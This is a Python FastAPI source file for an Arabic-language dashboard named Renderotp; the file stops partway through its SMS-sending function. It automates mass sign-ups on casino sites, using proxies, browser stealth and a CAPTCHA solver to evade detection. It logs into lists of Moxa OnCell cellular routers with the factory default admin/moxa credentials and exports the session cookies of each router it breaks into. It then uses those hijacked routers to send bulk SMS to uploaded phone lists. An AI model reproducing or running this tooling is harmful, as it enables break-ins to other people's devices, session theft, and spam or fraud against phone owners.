import asyncio
import base64
import csv
import io
import json
import os
import tempfile
import uuid
from datetime import datetime
from urllib.parse import urlparse
import random

from fastapi import FastAPI, UploadFile, File, Form, HTTPException
from fastapi.responses import HTMLResponse, StreamingResponse
from playwright.async_api import async_playwright

from stealth import get_fingerprint, STEALTH_JS
from captcha_solver import CaptchaSolver

app = FastAPI(title="Renderotp Panel")

TWOCAPTCHA_API_KEY = os.getenv("TWOCAPTCHA_API_KEY", "")
JOBS = {}
MOXA_SMS_JOBS = {}
MAX_PHONES = 500
SHOT_DIR = os.path.join(tempfile.gettempdir(), "renderotp_shots")
os.makedirs(SHOT_DIR, exist_ok=True)

# ========== MOXA PERSISTENCE ==========
MOXA_STORE = os.path.join(tempfile.gettempdir(), "moxa_jobs.json")
SMS_STORE = os.path.join(tempfile.gettempdir(), "moxa_sms_jobs.json")

def _load_json(path):
    try:
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception as e: print(f"[!] load error {path}: {e}")
    return {}

def _save_json(path, data):
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False)
    except Exception as e: print(f"[!] save error {path}: {e}")

MOXA_JOBS = _load_json(MOXA_STORE)
MOXA_SMS_JOBS = _load_json(SMS_STORE)

def _save_moxa_jobs(): _save_json(MOXA_STORE, MOXA_JOBS)
def _save_sms_jobs(): _save_json(SMS_STORE, MOXA_SMS_JOBS)

INDEX_HTML = """<!DOCTYPE html>
<html dir="rtl" lang="ar">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Renderotp | لوحة التحكم</title>
<link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&display=swap" rel="stylesheet">
<style>
  :root {
    --bg: #0b0f19; --card-bg: rgba(17, 24, 39, 0.7); --border: rgba(255, 255, 255, 0.08);
    --text: #f3f4f6; --text-muted: #9ca3af; --accent-blue: #0ea5e9;
    --accent-purple: #8b5cf6; --accent-green: #10b981;
  }
  * { box-sizing: border-box; }
  body { font-family: 'Cairo', sans-serif; background-color: var(--bg); background-image: radial-gradient(circle at 15% 50%, rgba(14, 165, 233, 0.08), transparent 25%), radial-gradient(circle at 85% 30%, rgba(139, 92, 246, 0.08), transparent 25%); color: var(--text); margin: 0; padding: 20px; display: flex; justify-content: center; min-height: 100vh; }
  .container { width: 100%; max-width: 1000px; }
  .header { text-align: center; margin-bottom: 30px; }
  .header h1 { font-size: 28px; margin: 0; background: linear-gradient(to right, var(--accent-blue), var(--accent-purple)); -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
  .header p { color: var(--text-muted); font-size: 14px; margin-top: 5px; }
  .tabs { display: flex; gap: 10px; margin-bottom: 20px; overflow-x: auto; padding-bottom: 5px; }
  .tab-btn { background: var(--card-bg); border: 1px solid var(--border); color: var(--text-muted); padding: 12px 24px; border-radius: 12px; cursor: pointer; font-family: inherit; font-weight: 600; font-size: 15px; transition: all 0.3s ease; white-space: nowrap; flex: 1; }
  .tab-btn.active { background: rgba(14, 165, 233, 0.15); border-color: var(--accent-blue); color: var(--accent-blue); box-shadow: 0 0 15px rgba(14, 165, 233, 0.2); }
  .tab-btn.moxa.active { background: rgba(139, 92, 246, 0.15); border-color: var(--accent-purple); color: var(--accent-purple); box-shadow: 0 0 15px rgba(139, 92, 246, 0.2); }
  
  /* Sub-tabs */
  .sub-tabs { display: flex; gap: 8px; margin-bottom: 20px; background: rgba(0,0,0,0.2); padding: 5px; border-radius: 12px; }
  .sub-tab-btn { flex: 1; padding: 10px; background: transparent; border: none; color: var(--text-muted); font-family: inherit; font-weight: 600; cursor: pointer; border-radius: 8px; transition: 0.3s; }
  .sub-tab-btn.active { background: rgba(139, 92, 246, 0.2); color: white; }

  .card { background: var(--card-bg); backdrop-filter: blur(12px); border: 1px solid var(--border); border-radius: 16px; padding: 24px; margin-bottom: 20px; box-shadow: 0 8px 32px rgba(0,0,0,0.3); display: none; animation: slideUp 0.4s ease; }
  .card.active { display: block; }
  h2 { font-size: 18px; margin-top: 0; margin-bottom: 20px; color: var(--text); }
  label { display: block; margin-bottom: 8px; color: var(--text-muted); font-size: 13px; font-weight: 600; }
  input, button, textarea { font-family: inherit; }
  input[type="text"], input[type="number"], input[type="password"], input[type="file"], textarea { width: 100%; padding: 12px; margin-bottom: 16px; background: rgba(0,0,0,0.3); border: 1px solid var(--border); border-radius: 10px; color: var(--text); font-size: 14px; transition: border-color 0.3s ease; }
  input:focus, textarea:focus { outline: none; border-color: var(--accent-blue); }
  .grid-3 { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 15px; }
  .grid-2 { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; }
  .btn { width: 100%; padding: 14px; border: none; border-radius: 10px; font-weight: 700; font-size: 16px; cursor: pointer; transition: transform 0.2s ease, box-shadow 0.2s ease; display: flex; justify-content: center; align-items: center; gap: 8px; }
  .btn:active { transform: scale(0.98); }
  .btn:disabled { opacity: 0.6; cursor: not-allowed; }
  .btn-blue { background: linear-gradient(135deg, #0ea5e9, #2563eb); color: white; }
  .btn-purple { background: linear-gradient(135deg, #8b5cf6, #6d28d9); color: white; }
  .btn-green { background: linear-gradient(135deg, #10b981, #059669); color: white; }
  .status-box { padding: 15px; background: rgba(0,0,0,0.4); border-radius: 10px; margin-top: 15px; font-size: 14px; display: none; border-right: 4px solid var(--accent-blue); }
  .progress-wrap { height: 6px; background: rgba(255,255,255,0.1); border-radius: 3px; margin: 15px 0; overflow: hidden; }
  .progress-bar { height: 100%; width: 0%; background: var(--accent-blue); transition: width 0.3s ease; }
  .progress-bar.purple { background: var(--accent-purple); }
  .table-container { max-height: 400px; overflow-y: auto; margin-top: 15px; border-radius: 10px; border: 1px solid var(--border); }
  table { width: 100%; border-collapse: collapse; text-align: right; font-size: 13px; }
  th { background: rgba(0,0,0,0.4); padding: 12px; color: var(--text-muted); position: sticky; top: 0; }
  td { padding: 12px; border-bottom: 1px solid var(--border); }
  .badge { padding: 4px 10px; border-radius: 20px; font-size: 11px; font-weight: 700; }
  .badge-success { background: rgba(16, 185, 129, 0.2); color: #34d399; }
  .badge-fail { background: rgba(239, 68, 68, 0.2); color: #f87171; }
  .download-link { display: none; margin-top: 15px; text-align: center; text-decoration: none; color: white; padding: 10px; background: rgba(16, 185, 129, 0.2); border: 1px solid var(--accent-green); border-radius: 8px; font-size: 14px; font-weight: 600; }
  @keyframes slideUp { from { opacity: 0; transform: translateY(10px); } to { opacity: 1; transform: translateY(0); } }
</style>
</head>
<body>
  <div class="container">
    <div class="header">
      <h1>⚡ Renderotp Dashboard</h1>
      <p>منصة الأتمتة والتحكم المتقدمة</p>
    </div>

    <div class="tabs">
      <button class="tab-btn active" onclick="switchTab('tab-casino', this)">🎰 تسجيل المواقع</button>
      <button class="tab-btn moxa" onclick="switchTab('tab-moxa', this)">🔐 أجهزة Moxa</button>
      <button class="tab-btn" onclick="switchTab('tab-inspector', this)">🕵️ المفتش</button>
    </div>

    <!-- CASINO TAB -->
    <div id="tab-casino" class="card active">
      <h2>⚙️ إعدادات التسجيل</h2>
      <form id="form">
        <label>ملف الأرقام (txt):</label>
        <input type="file" id="phones_file" accept=".txt" required>
        <div class="grid-3">
          <div><label>مقدمة الدولة:</label><input type="text" id="country_code" value="+970" required></div>
          <div><label>عدد الدورات:</label><input type="number" id="cycles" value="1" min="1" required></div>
          <div><label>فاصل (ثانية):</label><input type="number" id="delay" value="5" min="1" required></div>
        </div>
        <label>رابط الموقع (BASE_URL):</label>
        <input type="text" id="base_url" placeholder="https://real-site.com" required>
        <label>البروكسي (اختياري):</label>
        <input type="text" id="proxy_url" placeholder="http://user:pass@ip:port">
        <button type="submit" id="startBtn" class="btn btn-blue">🚀 بدء التسجيل</button>
      </form>
      <div class="status-box" id="status"></div>
      <div id="resultsContainer" style="display:none">
        <div class="progress-wrap"><div class="progress-bar" id="progressBar"></div></div>
        <p id="progressText" style="font-size:13px; color:var(--text-muted)"></p>
        <div class="table-container">
          <table id="resultsTable">
            <thead><tr><th>#</th><th>الرقم</th><th>الحالة</th><th>السبب</th></tr></thead>
            <tbody></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- MOXA TAB -->
    <div id="tab-moxa" class="card">
      <!-- Sub Tabs -->
      <div class="sub-tabs">
        <button class="sub-tab-btn active" onclick="switchSubTab('moxa-sub-login', this)">🔐 دخول الأجهزة</button>
        <button class="sub-tab-btn" onclick="switchSubTab('moxa-sub-sms', this)">📱 إرسال SMS</button>
      </div>

      <!-- Sub Tab: Login -->
      <div id="moxa-sub-login" class="sub-tab-content" style="display:block;">
        <h2>تسجيل أجهزة Moxa OnCell</h2>
        <form id="moxaForm">
          <label>ملف الأهداف (IP أو IP:Port):</label>
          <input type="file" id="moxa_file" accept=".txt" required>
          <div class="grid-2">
            <div><label>اسم المستخدم:</label><input type="text" id="moxa_user" value="admin" required></div>
            <div><label>كلمة المرور:</label><input type="password" id="moxa_pass" value="moxa" required></div>
          </div>
          <button type="submit" id="moxaBtn" class="btn btn-purple">🔓 بدء الدخول الآلي</button>
        </form>
        <div class="status-box" id="moxaStatus"></div>
        <div id="moxaResultsContainer" style="display:none">
          <div class="progress-wrap"><div class="progress-bar purple" id="moxaProgressBar"></div></div>
          <p id="moxaProgressText" style="font-size:13px; color:var(--text-muted)"></p>
          <div style="display:flex; gap:8px; flex-wrap:wrap; margin-bottom:10px;">
            <span class="badge badge-success" id="moxaSuccessBadge">✅ نجح: 0</span>
            <span class="badge badge-fail" id="moxaFailBadge">❌ فشل: 0</span>
            <span class="badge" style="background:rgba(255,255,255,0.1); color:var(--text-muted)" id="moxaTotalBadge">📊 الإجمالي: 0</span>
          </div>
          <a id="moxaDownloadLink" class="download-link" href="#">📥 تحميل النتائج الناجحة (CSV)</a>
          <div class="table-container">
            <table id="moxaResultsTable">
              <thead><tr><th>#</th><th>الهدف</th><th>الحالة</th><th>الملاحظة</th></tr></thead>
              <tbody></tbody>
            </table>
          </div>
        </div>
        <div id="moxaHistory" style="display:none; margin-top:20px;">
          <h3 style="color:var(--text-muted); font-size:13px; margin-bottom:8px;">📜 سجل العمليات السابقة</h3>
          <div class="table-container" style="max-height:220px;">
            <table id="moxaHistoryTable">
              <thead><tr><th>التاريخ</th><th>الحالة</th><th>النجاح</th><th>التقدم</th><th>عرض</th></tr></thead>
              <tbody></tbody>
            </table>
          </div>
        </div>
      </div>

      <!-- Sub Tab: SMS -->
      <div id="moxa-sub-sms" class="sub-tab-content" style="display:none;">
        <h2>إرسال رسائل SMS (تصرف كإنسان)</h2>
        <form id="moxaSmsForm">
          <div class="grid-2">
            <div>
              <label>ملف الأهداف (IP:Port):</label>
              <input type="file" id="sms_targets" accept=".txt" required>
            </div>
            <div>
              <label>ملف الأرقام (رقم في كل سطر):</label>
              <input type="file" id="sms_phones" accept=".txt" required>
            </div>
          </div>
          
          <label>نص الرسالة (أو ارفع ملف نصوص):</label>
          <textarea id="sms_msg_text" rows="2" placeholder="اكتب نص الرسالة هنا إذا لم ترفع ملفاً..."></textarea>
          <input type="file" id="sms_msg_file" accept=".txt">

          <div class="grid-3">
            <div><label>اسم المستخدم:</label><input type="text" id="sms_user" value="admin" required></div>
            <div><label>كلمة المرور:</label><input type="password" id="sms_pass" value="moxa" required></div>
            <div><label>تأخير بين الرسائل (ث):</label><input type="number" id="sms_delay" value="10" min="3" required></div>
          </div>
          
          <button type="submit" id="moxaSmsBtn" class="btn btn-purple">📤 بدء إرسال الرسائل</button>
        </form>
        <div class="status-box" id="moxaSmsStatus"></div>
        <div id="moxaSmsResultsContainer" style="display:none">
          <div class="progress-wrap"><div class="progress-bar purple" id="moxaSmsProgressBar"></div></div>
          <p id="moxaSmsProgressText" style="font-size:13px; color:var(--text-muted)"></p>
          <div style="display:flex; gap:8px; flex-wrap:wrap; margin-bottom:10px;">
            <span class="badge badge-success" id="moxaSmsSuccessBadge">✅ نجح: 0</span>
            <span class="badge badge-fail" id="moxaSmsFailBadge">❌ فشل: 0</span>
            <span class="badge" style="background:rgba(255,255,255,0.1); color:var(--text-muted)" id="moxaSmsTotalBadge">📊 الإجمالي: 0</span>
          </div>
          <div class="table-container">
            <table id="moxaSmsResultsTable">
              <thead><tr><th>#</th><th>الهدف</th><th>الرقم</th><th>الحالة</th><th>الملاحظة</th></tr></thead>
              <tbody></tbody>
            </table>
          </div>
        </div>
      </div>
    </div>

    <!-- INSPECTOR TAB -->
    <div id="tab-inspector" class="card">
      <h2>🕵️ مفتش الصفحات</h2>
      <form action="/inspect" method="get" target="_blank">
        <label>رابط الفحص:</label>
        <input type="text" name="url" placeholder="example.com" required>
        <label>بروكسي (اختياري):</label>
        <input type="text" name="proxy" placeholder="http://user:pass@ip:port">
        <button type="submit" class="btn btn-green">🔍 فحص الصفحة</button>
      </form>
    </div>

  </div>

<script>
function switchTab(tabId, btn) {
  document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
  document.querySelectorAll('.card').forEach(c => c.classList.remove('active'));
  btn.classList.add('active');
  document.getElementById(tabId).classList.add('active');
}

function switchSubTab(tabId, btn) {
  document.querySelectorAll('.sub-tab-btn').forEach(b => b.classList.remove('active'));
  document.querySelectorAll('.sub-tab-content').forEach(c => c.style.display = 'none');
  btn.classList.add('active');
  document.getElementById(tabId).style.display = 'block';
}

// ========== CASINO LOGIC ==========
const form=document.getElementById('form'), statusEl=document.getElementById('status'), resultsContainer=document.getElementById('resultsContainer');
let currentJob=null, pollTimer=null;
form.addEventListener('submit',async e=>{
  e.preventDefault(); const btn=document.getElementById('startBtn');btn.disabled=true;
  statusEl.style.display='block';statusEl.textContent='📤 جاري الرفع...';
  const fd=new FormData();
  fd.append('file',document.getElementById('phones_file').files[0]);
  fd.append('country_code',document.getElementById('country_code').value);
  fd.append('cycles',document.getElementById('cycles').value);
  fd.append('delay',document.getElementById('delay').value);
  fd.append('base_url',document.getElementById('base_url').value);
  fd.append('proxy_url',document.getElementById('proxy_url').value);
  try{
    const r=await fetch('/start',{method:'POST',body:fd}); const data=await r.json();
    if(!r.ok) throw new Error(data.detail||'خطأ');
    currentJob=data.job_id; statusEl.textContent=`✅ بدأت العملية (${data.total} محاولة)`;
    resultsContainer.style.display='block'; startPolling();
  }catch(err){statusEl.textContent='❌ '+err.message;btn.disabled=false;}
});
function startPolling(){if(pollTimer)clearInterval(pollTimer);pollTimer=setInterval(fetchStatus,2000);}
async function fetchStatus(){
  if(!currentJob)return;
  try{
    const r=await fetch('/status/'+currentJob); const data=await r.json();
    const pct=data.total?Math.round(data.done/data.total*100):0;
    document.getElementById('progressBar').style.width=pct+'%';
    document.getElementById('progressText').textContent=`${data.done} / ${data.total} (${pct}%) — ${data.status}`;
    const tb=document.querySelector('#resultsTable tbody');tb.innerHTML='';
    data.results.slice().reverse().forEach((r,i)=>{
      let badge = r.status==='otp_pending'?'<span class="badge badge-pending">OTP</span>':r.status==='success'?'<span class="badge badge-success">نجح</span>':'<span class="badge badge-fail">فشل</span>';
      tb.innerHTML+=`<tr><td>${data.results.length-i}</td><td dir="ltr">${r.phone}</td><td>${badge}</td><td>${r.reason||''}</td></tr>`;
    });
    if(['completed','error','stopped'].includes(data.status)){clearInterval(pollTimer);document.getElementById('startBtn').disabled=false;}
  }catch(e){console.error(e);}
}

// ========== MOXA LOGIN LOGIC ==========
const moxaForm=document.getElementById('moxaForm'), moxaStatus=document.getElementById('moxaStatus'), moxaResultsContainer=document.getElementById('moxaResultsContainer');
let currentMoxaJob=null, moxaPollTimer=null;
moxaForm.addEventListener('submit',async e=>{
  e.preventDefault(); const btn=document.getElementById('moxaBtn');btn.disabled=true;
  moxaStatus.style.display='block';moxaStatus.textContent='📤 جاري رفع الملف...';
  const fd=new FormData();
  fd.append('file',document.getElementById('moxa_file').files[0]);
  fd.append('user',document.getElementById('moxa_user').value);
  fd.append('password',document.getElementById('moxa_pass').value);
  try{
    const r=await fetch('/start-moxa',{method:'POST',body:fd}); const data=await r.json();
    if(!r.ok) throw new Error(data.detail||'خطأ');
    currentMoxaJob=data.job_id; localStorage.setItem('moxaJob', data.job_id);
    moxaStatus.textContent=`✅ بدأ الفحص (${data.total} هدف)`;
    moxaResultsContainer.style.display='block'; startMoxaPolling();
  }catch(err){moxaStatus.textContent='❌ '+err.message;btn.disabled=false;}
});
function startMoxaPolling(){if(moxaPollTimer)clearInterval(moxaPollTimer);moxaPollTimer=setInterval(fetchMoxaStatus,2000);}
async function fetchMoxaStatus(){
  if(!currentMoxaJob)return;
  try{
    const r=await fetch('/status-moxa/'+currentMoxaJob); const data=await r.json();
    if(data.detail){clearInterval(moxaPollTimer);return;}
    const pct=data.total?Math.round(data.done/data.total*100):0;
    document.getElementById('moxaProgressBar').style.width=pct+'%';
    document.getElementById('moxaProgressText').textContent=`${data.done} / ${data.total} (${pct}%) — ${data.status}`;
    const tb=document.querySelector('#moxaResultsTable tbody');tb.innerHTML='';
    let successCount = 0;
    data.results.slice().reverse().forEach((res,i)=>{
      if(res.status==='success') successCount++;
      let badge = res.status==='success'?'<span class="badge badge-success">نجح</span>':'<span class="badge badge-fail">فشل</span>';
      tb.innerHTML+=`<tr><td>${data.results.length-i}</td><td dir="ltr" style="text-align:left">${res.target}</td><td>${badge}</td><td dir="ltr" style="text-align:left;font-size:11px">${res.reason||''}</td></tr>`;
    });
    const sc = data.success_count || successCount || 0;
    const fc = (data.done || 0) - sc;
    document.getElementById('moxaSuccessBadge').textContent = '✅ نجح: ' + sc;
    document.getElementById('moxaFailBadge').textContent = '❌ فشل: ' + fc;
    document.getElementById('moxaTotalBadge').textContent = '📊 الإجمالي: ' + (data.total || 0);
    if(sc > 0){ const dl = document.getElementById('moxaDownloadLink'); dl.style.display='block'; dl.href='/download-moxa/'+currentMoxaJob; }
    if(['completed','error','stopped'].includes(data.status)){clearInterval(moxaPollTimer);moxaPollTimer=null;document.getElementById('moxaBtn').disabled=false;loadMoxaHistory();}
  }catch(e){console.error(e);}
}

// ========== MOXA SMS LOGIC ==========
const smsForm=document.getElementById('moxaSmsForm'), smsStatus=document.getElementById('moxaSmsStatus'), smsResultsContainer=document.getElementById('moxaSmsResultsContainer');
let currentSmsJob=null, smsPollTimer=null;

smsForm.addEventListener('submit',async e=>{
  e.preventDefault(); const btn=document.getElementById('moxaSmsBtn');btn.disabled=true;
  smsStatus.style.display='block';smsStatus.textContent='📤 جاري رفع الملفات...';
  const fd=new FormData();
  fd.append('targets', document.getElementById('sms_targets').files[0]);
  fd.append('phones', document.getElementById('sms_phones').files[0]);
  if(document.getElementById('sms_msg_file').files.length > 0) fd.append('msg_file', document.getElementById('sms_msg_file').files[0]);
  fd.append('msg_text', document.getElementById('sms_msg_text').value);
  fd.append('user', document.getElementById('sms_user').value);
  fd.append('password', document.getElementById('sms_pass').value);
  fd.append('delay', document.getElementById('sms_delay').value);
  
  try{
    const r=await fetch('/start-moxa-sms',{method:'POST',body:fd}); const data=await r.json();
    if(!r.ok) throw new Error(data.detail||'خطأ');
    currentSmsJob=data.job_id; localStorage.setItem('moxaSmsJob', data.job_id);
    smsStatus.textContent=`✅ بدأت العملية (${data.total} رسالة)`;
    smsResultsContainer.style.display='block'; startSmsPolling();
  }catch(err){smsStatus.textContent='❌ '+err.message;btn.disabled=false;}
});
function startSmsPolling(){if(smsPollTimer)clearInterval(smsPollTimer);smsPollTimer=setInterval(fetchSmsStatus,2000);}
async function fetchSmsStatus(){
  if(!currentSmsJob)return;
  try{
    const r=await fetch('/status-moxa-sms/'+currentSmsJob); const data=await r.json();
    if(data.detail){clearInterval(smsPollTimer);return;}
    const pct=data.total?Math.round(data.done/data.total*100):0;
    document.getElementById('moxaSmsProgressBar').style.width=pct+'%';
    document.getElementById('moxaSmsProgressText').textContent=`${data.done} / ${data.total} (${pct}%) — ${data.status}`;
    const tb=document.querySelector('#moxaSmsResultsTable tbody');tb.innerHTML='';
    let successCount = 0;
    data.results.slice().reverse().forEach((res,i)=>{
      if(res.status==='success') successCount++;
      let badge = res.status==='success'?'<span class="badge badge-success">نجح</span>':'<span class="badge badge-fail">فشل</span>';
      tb.innerHTML+=`<tr><td>${data.results.length-i}</td><td dir="ltr" style="text-align:left">${res.target}</td><td dir="ltr" style="text-align:left">${res.phone}</td><td>${badge}</td><td dir="ltr" style="text-align:left;font-size:11px">${res.reason||''}</td></tr>`;
    });
    const sc = data.success_count || successCount || 0;
    const fc = (data.done || 0) - sc;
    document.getElementById('moxaSmsSuccessBadge').textContent = '✅ نجح: ' + sc;
    document.getElementById('moxaSmsFailBadge').textContent = '❌ فشل: ' + fc;
    document.getElementById('moxaSmsTotalBadge').textContent = '📊 الإجمالي: ' + (data.total || 0);
    if(['completed','error','stopped'].includes(data.status)){clearInterval(smsPollTimer);smsPollTimer=null;document.getElementById('moxaSmsBtn').disabled=false;}
  }catch(e){console.error(e);}
}

// ========== HISTORY & RESUME ==========
async function loadMoxaHistory(){
  try{
    const r = await fetch('/moxa-jobs'); const data = await r.json();
    const el = document.getElementById('moxaHistory'); const tb = document.querySelector('#moxaHistoryTable tbody');
    if(!data.jobs || !data.jobs.length){el.style.display='none';return;}
    el.style.display='block'; tb.innerHTML='';
    data.jobs.slice(0,15).forEach(j=>{
      const d = new Date(j.created_at || Date.now()); const dt = d.toLocaleString('ar-EG');
      const btn = `<button onclick="viewMoxaJob('${j.job_id}')" style="padding:4px 12px; font-size:11px; background:rgba(139,92,246,0.2); border:1px solid var(--accent-purple); color:var(--accent-purple); border-radius:6px; cursor:pointer;">عرض</button>`;
      tb.innerHTML += `<tr><td style="font-size:11px">${dt}</td><td>${j.status}</td><td>${j.success_count}/${j.total}</td><td>${j.done}/${j.total}</td><td>${btn}</td></tr>`;
    });
  }catch(e){console.error(e);}
}
function viewMoxaJob(jobId){
  currentMoxaJob = jobId; localStorage.setItem('moxaJob', jobId);
  document.getElementById('moxaResultsContainer').style.display = 'block';
  fetchMoxaStatus(); if(!moxaPollTimer) startMoxaPolling();
}

document.addEventListener('DOMContentLoaded', () => {
  loadMoxaHistory();
  const saved = localStorage.getItem('moxaJob');
  if(saved){ currentMoxaJob = saved; document.getElementById('moxaResultsContainer').style.display = 'block'; fetchMoxaStatus(); moxaPollTimer = setInterval(fetchMoxaStatus, 2000); }
  
  const savedSms = localStorage.getItem('moxaSmsJob');
  if(savedSms){ currentSmsJob = savedSms; document.getElementById('moxaSmsResultsContainer').style.display = 'block'; fetchSmsStatus(); smsPollTimer = setInterval(fetchSmsStatus, 2000); }
  
  setInterval(loadMoxaHistory, 30000);
});
</script>
</body>
</html>
"""

@app.get("/", response_class=HTMLResponse)
async def index(): return INDEX_HTML

@app.get("/health")
async def health(): return {"status": "ok", "has_api_key": bool(TWOCAPTCHA_API_KEY)}

# ================= DOWNLOAD MOXA SUCCESS =================
@app.get("/download-moxa/{job_id}")
async def download_moxa(job_id: str):
    job = MOXA_JOBS.get(job_id)
    if not job: raise HTTPException(404, "job not found")
    buf = io.StringIO(); w = csv.writer(buf); w.writerow(["Target", "Status", "Cookies"])
    count = 0
    for r in job["results"]:
        if r.get("status") == "success":
            w.writerow([r.get("target", ""), r.get("status", ""), r.get("cookies", "")]); count += 1
    if count == 0: raise HTTPException(400, "لا توجد نتائج ناجحة للتحميل")
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv", headers={"Content-Disposition": f'attachment; filename="moxa_success_{job_id}.csv"'})

@app.get("/moxa-jobs")
async def moxa_jobs_list():
    items = []
    for jid, j in MOXA_JOBS.items():
        items.append({"job_id": jid, "status": j.get("status", ""), "total": j.get("total", 0), "done": j.get("done", 0), "success_count": j.get("success_count", 0), "created_at": j.get("created_at", ""), "user": j.get("user", "")})
    items.sort(key=lambda x: x.get("created_at", ""), reverse=True)
    return {"jobs": items}

# ================= MOXA LOGIN ROUTES =================
@app.post("/start-moxa")
async def start_moxa(file: UploadFile = File(...), user: str = Form(...), password: str = Form(...)):
    raw = await file.read()
    targets = [ln.strip() for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    if not targets: raise HTTPException(400, "الملف فارغ")
    job_id = str(uuid.uuid4())[:8]
    MOXA_JOBS[job_id] = {"status": "running", "total": len(targets), "done": 0, "results": [], "success_count": 0, "created_at": datetime.utcnow().isoformat(), "user": user}
    _save_moxa_jobs()
    asyncio.create_task(run_moxa_job(job_id, targets, user, password))
    return {"job_id": job_id, "total": len(targets)}

@app.get("/status-moxa/{job_id}")
async def status_moxa(job_id: str):
    if job_id not in MOXA_JOBS: raise HTTPException(404)
    return MOXA_JOBS[job_id]

async def run_moxa_job(job_id, targets, user, password):
    job = MOXA_JOBS[job_id]
    try:
        for target in targets:
            res = await moxa_login_async(target, user, password)
            job["results"].append(res); job["done"] += 1
            job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
            _save_moxa_jobs()
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    else: job["status"] = "completed"
    _save_moxa_jobs()

async def moxa_login_async(target_str, user, pw, timeout=15000):
    res = {"target": target_str, "status": "failed", "reason": ""}
    scheme = "http"; host = target_str
    if target_str.startswith("https://"): scheme = "https"; host = target_str.replace("https://", "").split("/")[0]
    elif target_str.startswith("http://"): host = target_str.replace("http://", "").split("/")[0]
    base = f"{scheme}://{host}"

    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
            ctx = await browser.new_context(ignore_https_errors=True)
            page = await ctx.new_page()
            await page.goto(f"{base}/Login.asp", wait_until="networkidle", timeout=timeout)
            await page.fill('input[name="Username"]', user)
            await page.fill('input[name="Password"]', pw)
            await page.click('input[name="Submit"]')
            await page.wait_for_load_state("networkidle", timeout=timeout)
            await page.goto(f"{base}/home.asp", wait_until="networkidle", timeout=timeout)
            content = await page.content()
            if "toplogo" in content and "InputPassword" not in content:
                res["status"] = "success"; res["reason"] = "Login Successful"
                cookies = await ctx.cookies(); res["cookies"] = json.dumps(cookies)
            else: res["reason"] = "Wrong credentials or blocked"
            await browser.close()
    except Exception as e: res["reason"] = str(e)[:100]
    return res

# ================= MOXA SMS ROUTES =================
@app.post("/start-moxa-sms")
async def start_moxa_sms(
    targets: UploadFile = File(...),
    phones: UploadFile = File(...),
    msg_file: UploadFile = File(None),
    msg_text: str = Form(""),
    user: str = Form(...),
    password: str = Form(...),
    delay: int = Form(...)
):
    t_raw = await targets.read()
    t_list = [ln.strip() for ln in t_raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    
    p_raw = await phones.read()
    p_list = [ln.strip() for ln in p_raw.decode("utf-8", errors="ignore").splitlines() if ln.strip() and not ln.startswith("#")]
    
    messages = []
    if msg_file and msg_file.filename:
        m_raw = await msg_file.read()
        messages = [ln.strip() for ln in m_raw.decode("utf-8", errors="ignore").splitlines() if ln.strip()]
    if not messages and msg_text.strip():
        messages = [msg_text.strip()]
        
    if not t_list or not p_list or not messages:
        raise HTTPException(400, "تأكد من رفع الأهداف والأرقام وتحديد نص الرسالة")

    # إنشاء قائمة المهام (كل هدف × كل رقم × كل رسالة)
    tasks = []
    for t in t_list:
        for p in p_list:
            # اختيار رسالة عشوائية أو بالتناوب
            msg = messages[len(tasks) % len(messages)]
            tasks.append((t, p, msg))

    job_id = str(uuid.uuid4())[:8]
    MOXA_SMS_JOBS[job_id] = {
        "status": "running", "total": len(tasks), "done": 0, "results": [], "success_count": 0,
        "created_at": datetime.utcnow().isoformat(), "user": user
    }
    _save_sms_jobs()
    asyncio.create_task(run_moxa_sms_job(job_id, tasks, user, password, delay))
    return {"job_id": job_id, "total": len(tasks)}

@app.get("/status-moxa-sms/{job_id}")
async def status_moxa_sms(job_id: str):
    if job_id not in MOXA_SMS_JOBS: raise HTTPException(404)
    return MOXA_SMS_JOBS[job_id]

async def run_moxa_sms_job(job_id, tasks, user, password, delay):
    job = MOXA_SMS_JOBS[job_id]
    try:
        for target, phone, msg in tasks:
            res = await moxa_send_sms_async(target, user, password, phone, msg)
            job["results"].append(res)
            job["done"] += 1
            job["success_count"] = sum(1 for r in job["results"] if r.get("status") == "success")
            _save_sms_jobs()
            # تأخير بشري بين الرسائل
            await asyncio.sleep(delay)
    except Exception as e:
        job["status"] = "error"; job["error"] = str(e)[:200]
    else:
        job["status"] = "completed"
    _save_sms_jobs()

async def moxa_send_sms_async(target_str, user, pw, phone, msg, timeout=20000):
    res = {"target": target_str, "phone": phone, "status": "failed", "reason": ""}
    scheme = "http"; host = target_str
    if target_str.startswith("https://"): scheme = "https"; host = target_str.replace("https://", "").split("/")[0]
    elif target_str.startswith("http://"): host = target_str.replace("http://", "").split("/")[0]
    base = f"{scheme}://{host}"

    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
            ctx = await browser.new_context(ignore_https_errors=True)
            page = await ctx.new_page()
            
            # 1. تسجيل الدخول
            await page.goto(f"{base}/Login.asp", wait_until="domcontentloaded", timeout=timeout)
            await page.fill('input[name="Username"]', user)
            await page.fill('input[name="Password"]', pw)
            await page.click('input[name="Submit"]')
            await page.wait_for_load_state("networkidle", timeout=timeout)
            
            # 2. الانتقال لصفحة الـ SMS
            await page.goto(f"{base}/manualSMS.asp", wait_until="domcontentloaded", timeout=timeout)
            await page.wait_for_timeout(1000)
            
            if "Login.asp" in page.url or "InputPassword" in await page.content():
                res["reason"] = "Session failed or redirected to login"
                await browser.close()
                return res
            
            # 3. ملء رقم الهاتف
            phone_filled = False
